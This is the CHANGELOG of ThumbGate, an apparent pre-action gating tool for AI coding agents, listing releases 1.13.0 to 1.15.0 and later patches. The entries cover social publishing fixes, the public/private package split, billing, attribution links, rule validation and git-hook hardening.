- [#1189](https://github.com/IgorGanapolsky/ThumbGate/pull/1189) [`3b2f8ba`](https://github.com/IgorGanapolsky/ThumbGate/commit/3b2f8ba0f2fb5fc1d4440095557ecd6b537210c9) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Fix three post-everywhere dispatcher contract mismatches discovered live
  2026-04-22 during the ChatGPT CPC ads campaign:
  - `postToLinkedIn` called `linkedin.publishPost({text})`; the module exports
    `publishTextPost(token, personUrn, text)`.
  - `postToThreads` called `threads.publishPost({text})`; no such export (real
    entry is `postTextThread({text, token, userId})`).
  - `postToBluesky` called `zernio.publishPost({text, platform})`; the real
    signature is `publishPost(content, platforms[], options)` with `accountId`
    required on each platform entry.

  All three now route through `zernio.publishToAllPlatforms(content,
{platforms:[<name>]})` — single code path, account discovery handled by
  Zernio. Contract tests in `tests/post-everywhere-channels.test.js` spy on
  `publishToAllPlatforms` and pin the call shape so this bug class cannot land
  again.

- [#1153](https://github.com/IgorGanapolsky/ThumbGate/pull/1153) [`b9d7f2c`](https://github.com/IgorGanapolsky/ThumbGate/commit/b9d7f2c5d39493f550b8a9926fd52d41d5038cd6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Keep the public ThumbGate server package resilient when private orchestration modules are absent by lazy-loading intent routing, handoff, hosted-job, and workflow-sprint surfaces instead of shipping them in the npm tarball.

- [#1153](https://github.com/IgorGanapolsky/ThumbGate/pull/1153) [`b9d7f2c`](https://github.com/IgorGanapolsky/ThumbGate/commit/b9d7f2c5d39493f550b8a9926fd52d41d5038cd6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Keep the public ThumbGate package resilient when private MCP intelligence modules are absent by lazy-loading org dashboard and reflector surfaces instead of shipping them in the npm tarball.

- [#1132](https://github.com/IgorGanapolsky/ThumbGate/pull/1132) [`0b97f19`](https://github.com/IgorGanapolsky/ThumbGate/commit/0b97f195b5c1dc179de9766bdfe41c413366f990) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - docs(directives): persist Product Architecture Split to CLAUDE.md / AGENTS.md / GEMINI.md

  Codify the two-repo product boundary on the three canonical directive
  files so future sessions — across Claude, Codex, and Gemini — don't
  drift the public shell back toward proprietary intelligence surfaces.
  - **Public shell** (`IgorGanapolsky/ThumbGate`, npm `thumbgate`): CLI,
    hook installer, adapter configs, local gate runner, public schemas,
    marketing. Thin by design.
  - **Private core** (`IgorGanapolsky/ThumbGate-Core`): ranking, policy
    synthesis, orchestration, billing intelligence, org visibility,
    licensed exports. Not published to npm, not required by public CI.

  Boundary rules: no re-expansion, wire protocol only, independent CI,
  dedicated worktrees, and no "split complete" claim without measurable
  deltas. Violation triggers (direct Core imports, public README
  describing Core-only features, Core API keys in public CI, Core as
  public runtime dependency) block merge.

  No runtime change — docs only.

- [#1157](https://github.com/IgorGanapolsky/ThumbGate/pull/1157) [`29c51b9`](https://github.com/IgorGanapolsky/ThumbGate/commit/29c51b9e3b7027de00d54827404b900d8a0c3c02) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - test(boundary): add public-core-boundary regression test

  CLAUDE.md / AGENTS.md / GEMINI.md mandate a regression test at
  `tests/public-core-boundary.test.js` to pin fixes that preserve the
  Product Architecture Split. Until now this file did not exist on main,
  so each "split complete" claim was unverifiable.

  The test asserts three directive-codified violation triggers:
  1. No packaged JS/TS file imports `thumbgate-core`, `@thumbgate/core`,
     or `../ThumbGate-Core`. Public code must talk to Core over a wire
     protocol, never direct `require`.
  2. `package.json` does not list Core in `dependencies`,
     `peerDependencies`, or `optionalDependencies`.
  3. The npm bundle file count stays below a ceiling (260 currently, with
     ~50-file headroom over today's 212) to catch silent re-expansion.

  All three pass against the current public shell. This test is the
  canonical home for future boundary fixes.

- [#1133](https://github.com/IgorGanapolsky/ThumbGate/pull/1133) [`a419771`](https://github.com/IgorGanapolsky/ThumbGate/commit/a419771fb62822cb5d108b5e3b22daa8c45ce409) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Keep the public ThumbGate package boundary thin by removing non-runtime workflow, tracing, and sales pipeline scripts from the published tarball.

- [#1140](https://github.com/IgorGanapolsky/ThumbGate/pull/1140) [`d675466`](https://github.com/IgorGanapolsky/ThumbGate/commit/d675466984975297f4ba8000289b3e2e961537e6) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Keep the public ThumbGate package boundary aligned with ThumbGate-Core by
  loading private-core modules optionally in the public shell, and update
  the Pro CLI verification to reflect the current private-core split.

- [#1138](https://github.com/IgorGanapolsky/ThumbGate/pull/1138) [`cbf8c25`](https://github.com/IgorGanapolsky/ThumbGate/commit/cbf8c25df449cf346e323f2ceb186c4b4ae556b1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Treat pending changesets as an audited no-op path in the npm publish guard so main no longer fails when release-relevant content lands ahead of the next versioned publish.

- [#1155](https://github.com/IgorGanapolsky/ThumbGate/pull/1155) [`06a8e25`](https://github.com/IgorGanapolsky/ThumbGate/commit/06a8e2548ac9151dcdc685545de590946f877df4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - test(reflector-agent): isolate from developer feedback DB

  The `reflector-agent.test.js` unit tests call `checkRecurrence`, which
  transitively reads `memory-log.jsonl` under the resolved feedback dir.
  On developer machines with a populated lesson DB, assertions that
  expect zero matches (`severity: 'info'`, `recurrence.count: 0`) flip
  to `'warning'` / `1` because real recurring-mistake memories leak in.

  Pin `THUMBGATE_FEEDBACK_DIR` to a fresh empty `mkdtempSync` dir for the
  lifetime of the file, and restore the prior value in an `after` hook.
  This lets the full verification chain run head-to-tail without one
  stray test stopping the `&&` chain.

  No runtime change. Tests only.

- [#1233](https://github.com/IgorGanapolsky/ThumbGate/pull/1233) [`fd01a68`](https://github.com/IgorGanapolsky/ThumbGate/commit/fd01a6807a369061d98b4d22099cc4bf34c6721d) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Replace customer-facing Pre-Action Gates language with Pre-Action Checks across public docs, package metadata, plugin manifests, and marketing surfaces.

- [#1173](https://github.com/IgorGanapolsky/ThumbGate/pull/1173) [`019e3a3`](https://github.com/IgorGanapolsky/ThumbGate/commit/019e3a384c5ff31a2a1630645dd1818946935fb1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Align `scripts/social-reply-monitor.js` and `scripts/social-analytics/poll-all.js`
  with the CLAUDE.md X/Twitter retirement (2026-04-20). The reply monitor's
  `checkXReplies` branch (plus its `collectXSearchCandidates`,
  `isRevenueRelevantXTweet`, `buildOwnedConversationQuery`, and `DEFAULT_X_HANDLE`
  helpers) has been removed — the default platform list is now `['reddit', 'linkedin']`.
  `LEGACY_POLLERS` no longer contains the `x` entry, and `scripts/social-analytics/pollers/x.js`
  and `scripts/social-analytics/publishers/x.js` have been deleted. The
  `social:poll:x` npm script has been removed. Tests in
  `tests/social-reply-monitor.test.js`, `tests/zernio-canonical-pollers.test.js`,
  and `tests/social-analytics.test.js` are pinned to the new surface.

- [#1268](https://github.com/IgorGanapolsky/ThumbGate/pull/1268) [`377385e`](https://github.com/IgorGanapolsky/ThumbGate/commit/377385e03f4c91fae7a25685e6bbb8c25bc03037) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(operational-summary): throw on 401/403 instead of silently falling back to empty local ledger

  The hosted billing summary client used a `try { hosted } catch { local }` pattern that swallowed auth failures. When the operator key expired, the CLI reported $0.00 revenue even though Stripe had real charges — because the local ledger was empty and the 401 was caught silently.

  Now 401/403 throw `hosted_summary_unauthorized` with an actionable message (re-auth the operator key). Non-auth failures (503, network) still fall back to local, but the result is tagged `source: 'local-unverified'` with `hostedStatus` so downstream consumers can distinguish verified from unverified revenue.

- [#1199](https://github.com/IgorGanapolsky/ThumbGate/pull/1199) [`84d5d56`](https://github.com/IgorGanapolsky/ThumbGate/commit/84d5d5666a6e3b6ebfa9d140c2ce8d8fd1163cf1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - marketing(roo-sunset): Cline-migration campaign + SEO guide

  Adds `docs/marketing/roo-sunset/` copy for LinkedIn / Reddit r/ClaudeAI / Bluesky / Threads (all four live via Zernio 2026-04-22) and `public/guides/roo-code-alternative-cline.html` as the SEO landing for the Roo sunset narrative. Pairs with the new Cline adapter to convert Roo's 2026-05-15 shutdown into ThumbGate installs.

- [#1259](https://github.com/IgorGanapolsky/ThumbGate/pull/1259) [`ad62ce7`](https://github.com/IgorGanapolsky/ThumbGate/commit/ad62ce786a95b674a665ca44e00b380a4cea7be8) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Make eval fixtures scanner-safe by replacing secret-shaped committed test data with runtime-expanded placeholders, and add regression coverage to prevent future GitGuardian-style false positives.

- [#1272](https://github.com/IgorGanapolsky/ThumbGate/pull/1272) [`6d5b82f`](https://github.com/IgorGanapolsky/ThumbGate/commit/6d5b82ffaaa91fee30dd80226d634aa83af0ca90) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(pricing): correct stale $99/seat Team price in .well-known/llms.txt and extend parity guard

  AI crawlers reading `.well-known/llms.txt` were being served the retired `$99/seat/mo` Team anchor. The canonical anchor per `docs/COMMERCIAL_TRUTH.md` has been `$49/seat/mo with a 3-seat minimum` since mid-April 2026; every HTML surface, server-side constant (`TEAM_MONTHLY_PRICE_DOLLARS`), and README already uses $49. The llms.txt leak was the last unguarded public surface.

  Also extends `tests/public-package-parity.test.js` to scan `.well-known/` text surfaces in addition to HTML, so this class of leak is caught in CI next time.

- [#1231](https://github.com/IgorGanapolsky/ThumbGate/pull/1231) [`256450a`](https://github.com/IgorGanapolsky/ThumbGate/commit/256450a0ea899a84598b2529a843ab34fd08b799) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(billing): differentiate ThumbGate Free/Pro/Team with tier-specific product icons

  CEO flagged that the Stripe product catalog renders "ThumbGate Team" and "ThumbGate Pro" with the same icon. Root cause: `scripts/billing.js` always shipped `thumbgate-icon-512.png` in `product_data.images` regardless of plan, so Stripe had no way to draw them differently.
  - Added `public/assets/brand/thumbgate-mark-{pro,team}.svg` and rendered 512×512 PNGs. Pro adds a gold PRO ribbon to the upper-right; Team adds a violet pill with three stacked member dots. The core TG gate glyph is unchanged so cross-surface brand continuity holds.
  - Introduced `resolveTierIconUrl(planId, appOrigin)` in `scripts/billing.js`; `buildCheckoutProductData` now accepts `planId` and picks the right icon per plan.
  - Added `scripts/stripe-sync-product-images.js` (idempotent) to patch the `images` field on existing dashboard Products so already-created Team/Pro rows stop rendering as twins. Must run post-deploy once the PNGs are live on the public shell.
  - Regression test in `tests/billing.test.js` pins three distinct URLs for free/pro/team checkout payloads; `tests/public-static-assets.test.js` confirms the public shell serves the two new PNGs.

  Follow-up (not in this PR): the core TG monogram still has no thumb silhouette despite the product name. Separate design session to consider integrating the thumb gesture into the primary mark.

- [#1273](https://github.com/IgorGanapolsky/ThumbGate/pull/1273) [`f8f9570`](https://github.com/IgorGanapolsky/ThumbGate/commit/f8f95700f85d0f33ec3f63b529f9f660bee19ef2) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a managed-model candidate catalog and CLI planner so ThumbGate can rank and benchmark new providers like Tinker Kimi K2.6 and Qwen3.6 against real gate-eval, prompt-eval, and ThumbGate Bench workflows before routing production traffic.

- [#1125](https://github.com/IgorGanapolsky/ThumbGate/pull/1125) [`856b818`](https://github.com/IgorGanapolsky/ThumbGate/commit/856b81855de840b764226f0e5666bbc0114031b4) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add AI recommendation visibility guides for topical presence and relational knowledge, and update touched marketing links to use the landing site at usethumbgate.com.

- [#1277](https://github.com/IgorGanapolsky/ThumbGate/pull/1277) [`57a465f`](https://github.com/IgorGanapolsky/ThumbGate/commit/57a465f7c1972bf7ac2e574d708f5e48d627167e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(gates): harden GitHub Actions workflow dispatch decisions

  `gh workflow run` is now classified as a governed high-risk action. Decision evaluation requires workflow-dispatch evidence for environment, workflow file, ref, HEAD SHA, and expected job, blocks mismatches before execution, and returns deliberation/consistency-check instructions for high-risk actions.

  The public repository was also scrubbed of obsolete project-specific proof lanes and source comments so ThumbGate no longer carries unrelated customer/repo names in tracked files.

- [#1159](https://github.com/IgorGanapolsky/ThumbGate/pull/1159) [`6fd61b6`](https://github.com/IgorGanapolsky/ThumbGate/commit/6fd61b6633678dff2e00f8ee85a1c3afee3e0f97) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Route LinkedIn and Threads publishing through Zernio when `ZERNIO_API_KEY` is
  set, collapsing three token rotations (LinkedIn, Threads, Bluesky) to a single
  Zernio OAuth bundle. Direct-API publishers remain the fallback when the key is
  absent and can be forced back on with `THUMBGATE_USE_DIRECT_PUBLISHERS=1`
  (emergency escape parallel to `THUMBGATE_USE_DIRECT_POLLERS=1` for analytics).
  Reddit, Instagram, YouTube, Dev.to, and TikTok stay on direct-API because
  Zernio cannot match their content shapes (subreddit+title, media, video,
  articles).

## 1.15.0

### Minor Changes

- [#1121](https://github.com/IgorGanapolsky/ThumbGate/pull/1121) [`bc32329`](https://github.com/IgorGanapolsky/ThumbGate/commit/bc32329f91efbeda0ea34ca5949ec918959489cf) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add one-shot integration bridge for [agent-architect-kit](https://github.com/ultrathink-art/agent-architect-kit) per-role memory directories.

  `scripts/integrations/architect-kit-memory-bridge.js` parses `agents/state/memory/<role>.md` files (Mistakes / Learnings / Stakeholder Feedback / Session Log sections) and emits ThumbGate feedback entries: Mistakes → thumbs-down with `whatWentWrong`, Learnings → thumbs-up with `whatWorked`, Stakeholder Feedback polarity-flipped on negative keywords, Session Log skipped. Every entry tagged `architect-kit` + `role:<name>` + source section for auditable rollback. Ingested entries flow through the standard lesson-DB / Thompson Sampling / prevention-rule pipeline, so architect-kit users can promote their markdown memory into PreToolUse-enforced hooks.

  CLI: `npm run integrations:architect-kit:import -- --dir=<path> [--role=<name>] [--dry-run] [--json]`.

  Also harvests six high-ROI patterns from architect-kit's annotated CLAUDE.md into a new _Hard-Won Lessons_ section (fix-on-fix signal, rapid-push batching, ZERO/ALWAYS behavioral thresholds, memory-instructions coupling, post-deploy-gate nuance, `require.main === module` path-resolve fix) each with an explicit `# WHY` tying to a specific incident class.

  Test coverage: 16 dependency-injected unit tests pinned into `npm test` via the test-suite parity guard.

- [#1100](https://github.com/IgorGanapolsky/ThumbGate/pull/1100) [`f3e40ca`](https://github.com/IgorGanapolsky/ThumbGate/commit/f3e40ca41ae8d28a2e3ead987826fb39657d889e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Expand the Bayes-optimal gate's loss matrix to 49 falseAllow tiers (self-protect, kill-gate, hooks-disable, db-drop-production, deploy-env-secret-exposure, mcp-sql-delete, supply-chain, network-egress, …) and 5 falseBlock tiers, so cost-weighted decisions cover the full blast-radius spectrum instead of bucketing everything under `default`.

  Add cross-session canonical-hash lesson dedup. `scripts/lesson-canonical.js` normalizes lessons via lowercase → punctuation strip → stop-word drop → trailing-s stem → sort → SHA-256, so two lessons that differ only in phrasing collapse to the same 16-hex hash. Wired into `captureFeedback` (stamps `canonicalHash` on each memory record), `findSimilarLesson` (canonical match short-circuits Jaccard with `matchType: 'canonical'`), and `lesson-db.findDuplicate` (canonical fallback when exact-text miss).

  Add a summarize-then-expand pack assembly strategy to ContextFS. Opt in via `summarizeThenExpand: true` / `strategy: 'summarize-then-expand'` on `constructContextPack`. Pass 1 reserves ~35% of `maxChars` for a wide roster of `title + one-line hint` summaries; pass 2 walks top-down upgrading to full `structuredContext` while the remaining budget can absorb the delta. Under tight budgets the pack surfaces more of the corpus (broad recall) while still spending depth on the top-ranked hits.

- [#1092](https://github.com/IgorGanapolsky/ThumbGate/pull/1092) [`a137117`](https://github.com/IgorGanapolsky/ThumbGate/commit/a1371178b285f0c9c2ea2a36a9054094e821c275) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(public): first-party numbers page + freshness markers for SEO 2026 trust signals

  Ships `/numbers` — a live first-party-data page rendered from the same local
  scripts that power the CLI (`scripts/gate-stats.js`, `scripts/token-savings.js`,
  `scripts/bayes-optimal-gate.js`). Every number links back to its source script
  so AI retrievers can cite with provenance.

  The page surfaces:
  - Active gates (manual + auto-promoted)
  - Actions blocked / warned
  - Top blocked gate + last promotion
  - Estimated hours saved, LLM dollars saved, tokens not spent
  - Bayes error rate of the intervention scorer

  JSON-LD includes `SoftwareApplication`, `Dataset` with `variableMeasured`
  PropertyValue entries, and stable `Person` authorship with `sameAs` links
  (GitHub, LinkedIn). Regenerate via `npm run numbers:generate`.

  Also stamps consistent authorship + visible `Updated:` markers +
  `dateModified` JSON-LD on five public pages that previously lacked them:
  `learn.html`, `lessons.html`, `codex-plugin.html`, `pro.html`,
  `dashboard.html`.

  Rationale: the 2026-04 SEJ "What Search Engines Trust Now" analysis ranks
  first-party data, freshness, and extractability as the signals most durable
  against AI-synthesis ambiguity. ThumbGate's operational metrics are unique —
  nobody else can fake "180 blocks last month" because they don't run the
  gates. Publishing them as schema-marked-up Dataset + SoftwareApplication on a
  page dated the same day it's regenerated hits all three signals at once.

  Regression guards: `tests/numbers-page.test.js` pins JSON-LD contract,
  authorship, source-link provenance, and freshness markers on all five pages.

- [#1103](https://github.com/IgorGanapolsky/ThumbGate/pull/1103) [`d7101d4`](https://github.com/IgorGanapolsky/ThumbGate/commit/d7101d4f709f7ac7cd6259ebb41537ec054c622c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add a pre-promotion rule validator (scripts/rule-validator.js) that gates
  every auto-promoted prevention rule before it lands in
  synthesized-rules.jsonl. Inspired by the Autogenesis self-evolving agent
  protocol (arxiv 2604.15034): we already had capability-gap identification,
  candidate generation, and integration — this plugs the missing "validate
  before integrate" phase.

  A proposed rule is now promotable iff it fires on the seed lesson that
  triggered promotion AND its precision on recent overlapping-tag events
  clears a floor (default 0.8). Rules that fail either invariant are parked
  in a new rejected-rules.jsonl side log with a machine-readable reason
  (rule_does_not_match_seed_lesson, precision_below_floor,
  insufficient_sample, no_firings_in_sample, invalid_rule_shape) so
  operators can audit silent rejections. Thresholds are overridable; the
  validator is a pure function (no IO) and covered by 15 new tests.

### Patch Changes

- [#1118](https://github.com/IgorGanapolsky/ThumbGate/pull/1118) [`70adc79`](https://github.com/IgorGanapolsky/ThumbGate/commit/70adc79557c6ea68848edd8844f8c5443597c9a9) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Route every outbound checkout link through the existing `/go/pro` tracked-link redirector and lock its behavior with tests.

  The `/go/:slug` redirector in `src/api/server.js` (`serveTrackedLinkRedirect`, line ~1305) already handled attribution — forwarding `utm_source`/`utm_medium`/`utm_campaign`/`utm_content` to `/checkout/:plan` and writing first-party telemetry via `buildTrackedLinkAttribution`. The problem was that README, SKILL docs, dashboard CTAs, postinstall banner, Reddit/dev.to autopilot posts, and `scripts/commercial-offer.js` all linked _directly_ at `https://buy.stripe.com/7sY...`, bypassing the redirector. Result: Plausible saw referrer but not campaign; Stripe saw conversions but not source; attribution was structurally impossible.

  Replaces the raw `buy.stripe.com` CTA across 10 surfaces with `https://thumbgate-production.up.railway.app/go/pro?utm_source=<channel>` (and `&utm_campaign=autopilot` on scheduled posts): three SKILL.md copies (`.agents/`, `.claude/`, `skills/`), `public/dashboard.html` (demo + live CTAs), `public/lessons.html`, `.github/workflows/marketing-autopilot.yml` (Reddit + dev.to posts), `scripts/ralph-mode-ci.js`, and `scripts/commercial-offer.js` (`PRO_MONTHLY_PAYMENT_LINK`).

  Adds three `tests/api-server.test.js` cases that pin the redirector's public contract: param-preserving 302 for `/go/pro?utm_source=…`, default attribution for bare `/go/pro`, and 404 JSON for unregistered slugs. Updates `tests/cli.test.js`, `tests/postinstall.test.js`, and `tests/thumbgate-skill.test.js` to match the new canonical URL surface.

- [#1126](https://github.com/IgorGanapolsky/ThumbGate/pull/1126) [`a75511c`](https://github.com/IgorGanapolsky/ThumbGate/commit/a75511c4fbaf91e42a09362d0cdcde067d7c9faa) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(social): never publish "blocked 0 mistakes, saving ~0 hours" stats posts

  When `getMeteredUsageSummary` returns zero blocks AND zero warnings AND zero active agents for the period, `generateWeeklyStatsPost` now sets `suppressed: true` with a human-readable `suppressedReason`. `scripts/weekly-auto-post.js` refuses to write the markdown file or call any publisher when suppressed. `scripts/social-post-hourly.js` routes the `stats` angle (and the default branch) through an evergreen fallback chain (`educational` / `hot-take` / `tip`) so the daily post cron never ships raw zero-stats text.

  Triggered by a 2026-04-21 CEO thumbs-down on a Bluesky post reading "This week ThumbGate blocked 0 mistakes, saving ~0 hours. Pre-action gates > post-mortem fixes." The two existing offending posts were deleted live via `com.atproto.repo.deleteRecord`; this patch prevents the pattern from ever publishing again and adds regression tests in `tests/metaclaw-features.test.js`, `tests/weekly-auto-post.test.js`, and `tests/social-post-hourly.test.js`.

- [#1115](https://github.com/IgorGanapolsky/ThumbGate/pull/1115) [`ddcbffd`](https://github.com/IgorGanapolsky/ThumbGate/commit/ddcbffdcc7254a00056c9fe4d27a0540ebdfa38c) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Wire Bluesky reply monitoring into Ralph Loop (hourly CI) as a draft-only step.

  Zernio exposes no inbound/comments API as of 2026-04-21 (probed — `/inbox`, `/comments`, `/conversations`, `/messages`, `/dms`, `/threads`, `/engagements`, `/replies` all return 404 with HTML shell while `/accounts` returns 200 JSON). The Zernio Inbox add-on visible on the billing dashboard is a human-only surface. Reply monitoring for Bluesky therefore uses direct AT Protocol: `scripts/social-reply-monitor-bluesky.js` polls `app.bsky.notification.listNotifications` on the user's PDS and queues drafts to `.thumbgate/reply-drafts.jsonl`. The monitor never auto-posts — a draft-only posture was made mandatory after a CEO thumbs-down on AI-pitch reply voice.

  New `reply-monitor-bluesky` step in `scripts/ralph-loop.js` gated on `requiredEnvAll: ['BLUESKY_HANDLE','BLUESKY_APP_PASSWORD']`. Workflow env block in `.github/workflows/ralph-loop.yml` passes the new repo secrets. Tests in `tests/ralph-loop.test.js` pin the step list and skip-reason contract.

  Also ships two one-shot operator tools: `scripts/bluesky-list-actionable.js` dumps un-replied notifications for human triage, `scripts/bluesky-delete-replies.js` rolls back via `com.atproto.repo.deleteRecord`. The `skills/bluesky-engagement/SKILL.md` is the authoritative reference for credential rotation and the voice guardrail lesson.

- [#1123](https://github.com/IgorGanapolsky/ThumbGate/pull/1123) [`2c17f45`](https://github.com/IgorGanapolsky/ThumbGate/commit/2c17f45c76075d54ed09fca0198c8c2f27be73af) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add the ThumbGate native messaging audit CLI and browser bridge safety guides for browser automation safety and native messaging host security.

- [#1119](https://github.com/IgorGanapolsky/ThumbGate/pull/1119) [`6e28801`](https://github.com/IgorGanapolsky/ThumbGate/commit/6e2880115ec815c374f3b86a314e22bb0dd44a4e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Adopt Git 2.54 local config hooks for ThumbGate installs, keep older Git clients on `core.hooksPath`, and harden proof/test temp repos against ambient operator hooks.

- [#1119](https://github.com/IgorGanapolsky/ThumbGate/pull/1119) [`6e28801`](https://github.com/IgorGanapolsky/ThumbGate/commit/6e2880115ec815c374f3b86a314e22bb0dd44a4e) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(installer): harden git-hook-installer.js against SonarCloud quality-gate findings
  - Tighten hook file permissions from `0o755` to `0o700`. Git runs hooks as the
    same user that invoked the git command, so group/other execute bits served
    no purpose and only widened the attack surface (SonarCloud S2612).
  - Replace `require.main === module` with an explicit `isCliEntrypoint()` helper
    comparing `require.main.filename` against `__filename`. The strict-equality
    idiom tripped SonarCloud S3403 ("this check will always be false") under its
    TypeScript flow analyzer; the filename-based check has no such ambiguity and
    also makes the CLI-detection path unit-testable.
  - Document why `spawnSync('git', …)` is safe with a NOSONAR annotation
    (S4036 hotspot review). The installer must honor the developer's PATH
    because git ships from a dozen different locations (brew, apt, scoop,
    Xcode, Git-for-Windows); args is always an array, so no shell interpolation
    risk; and the command literal is hard-coded, not user-supplied.

  Adds regression tests covering the new owner-only permission bits and the
  new `isCliEntrypoint` helper.

- [#1105](https://github.com/IgorGanapolsky/ThumbGate/pull/1105) [`56370d5`](https://github.com/IgorGanapolsky/ThumbGate/commit/56370d53731e1890cff5a1b4ff54ad9bd4e6bc09) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Hard-block destructive local shell actions in default gates and render CLI thumbs-down feedback with the correct label.

- [#1106](https://github.com/IgorGanapolsky/ThumbGate/pull/1106) [`9843fdc`](https://github.com/IgorGanapolsky/ThumbGate/commit/9843fdc4fe13927a1d9dd2ef4654fc558f32bde1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add the ThumbGate harness optimization audit CLI and a proof-linked SEO guide for AI agent harness optimization.

- [#1004](https://github.com/IgorGanapolsky/ThumbGate/pull/1004) [`e7dc1c6`](https://github.com/IgorGanapolsky/ThumbGate/commit/e7dc1c626e63fe64c636e0b2426a86ade18fabc1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Route `main`-targeting PR manager merges through `/trunk merge` comments so autonomous merge requests work under Enterprise Managed User accounts without falling back to blocked GraphQL merge mutations.

- [#1095](https://github.com/IgorGanapolsky/ThumbGate/pull/1095) [`78b45f5`](https://github.com/IgorGanapolsky/ThumbGate/commit/78b45f511005a764ce164c8fb81d1095786ffc6a) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Pin the runtime protobuf dependency to a patched release so clean ThumbGate installs avoid the protobufjs critical advisory.

- [#1111](https://github.com/IgorGanapolsky/ThumbGate/pull/1111) [`fa777d1`](https://github.com/IgorGanapolsky/ThumbGate/commit/fa777d1a84ae769fb4610c1f4034d3a5f88d492f) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - fix(social): route social CTAs through tracked landing page

  404 posts published via Zernio over the last 30 days produced 0 rows in
  `.claude/memory/feedback/funnel-events.jsonl` because every post CTA
  linked to `github.com/IgorGanapolsky/ThumbGate`, which never touches the
  funnel tracker. Attribution blindness: 4 lifetime installs across 404
  posts was the result.

  Primary CTA in every Zernio-published angle/caption now routes through
  `https://thumbgate-production.up.railway.app/numbers`. `tagUrlsInText`
  auto-injects `utm_source=zernio&utm_medium=social&utm_campaign=organic`
  because the landing domain is already in `TRACKABLE_DOMAINS`. GitHub is
  retained as a secondary "Source (MIT)" reference for credibility.

  Covers:
  - `scripts/social-post-hourly.js` — daily LinkedIn/X poster, 7 content
    angles. `horror-story`, `tip`, `product-demo` now lead with the
    tracked landing URL.
  - `scripts/social-analytics/post-video.js` — TikTok/YouTube/Instagram
    captions. TikTok and YouTube now lead with the tracked landing URL;
    Instagram unchanged (uses "link in bio" — no inline URLs).

  Regression guards in `tests/social-post-hourly.test.js` and
  `tests/post-video.test.js` fail if any angle/caption regresses to a
  github-only CTA.

  Also wires the `/numbers` handler in `src/api/server.js` through
  `servePublicMarketingPage` so the `landing_page_view` telemetry and a
  `discovery/landing_view` entry in `funnel-events.jsonl` are both
  captured with the UTM metadata attached to the inbound request. Before
  this wire, `/numbers` views wrote only to `telemetry-pings.jsonl`
  (invisible to `npm run feedback:summary` and `bin/cli.js cfo --today`),
  leaving the funnel ledger empty despite 404 published Zernio posts.
  Other marketing pages (`/`, `/dashboard`) already routed through
  `servePublicMarketingPage` and now automatically inherit the
  funnel-ledger write as well.

- [#1102](https://github.com/IgorGanapolsky/ThumbGate/pull/1102) [`186caf5`](https://github.com/IgorGanapolsky/ThumbGate/commit/186caf5caf845ab94c068d70f2032ba08707f1fa) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Accept the Socket Security Pull Request Alerts context in branch-protection congruence checks.

## 1.14.0

### Minor Changes

- [#1093](https://github.com/IgorGanapolsky/ThumbGate/pull/1093) [`f0453e4`](https://github.com/IgorGanapolsky/ThumbGate/commit/f0453e45a4a2052d16322509b9941fe768997dd1) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - Add decision-ready operator artifact pulses for PR health, Reliability Gateway state, revenue prioritization, and release readiness.

  The new `thumbgate artifacts` CLI command and `generate_operator_artifact` MCP tool expose typed JSON or Markdown summaries so agents can progressively load high-level decisions instead of stitching together low-level telemetry calls.

### Patch Changes

- [#979](https://github.com/IgorGanapolsky/ThumbGate/pull/979) [`0f56b0d`](https://github.com/IgorGanapolsky/ThumbGate/commit/0f56b0d508dbd0701d002df9e6feabafbb3a1a65) Thanks [@dependabot](https://github.com/apps/dependabot)! - Add the release note required for the `@huggingface/transformers` 4.1.0 dependency bump so manifest-only Dependabot updates pass ThumbGate's release hygiene checks.

## 1.13.0

### Minor Changes

- [#1059](https://github.com/IgorGanapolsky/ThumbGate/pull/1059) [`095cb8c`](https://github.com/IgorGanapolsky/ThumbGate/commit/095cb8c289546ccf7a957664d8d01c64ccd07aa3) Thanks [@IgorGanapolsky](https://github.com/IgorGanapolsky)! - feat(analytics): Zernio as canonical social stack; trim direct-API pollers to opt-in fallback

  `scripts/social-analytics/poll-all.js` now runs only `github + plausible + zernio`
  by default. The seven direct-API pollers (reddit, linkedin, x, threads,
  instagram, youtube, tiktok) move to a `LEGACY_POLLERS` list that activates
  only when `THUMBGATE_USE_DIRECT_POLLERS=1`.

  Adds `scripts/social-analytics/zernio-status.js` (npm run `social:zernio:status`)
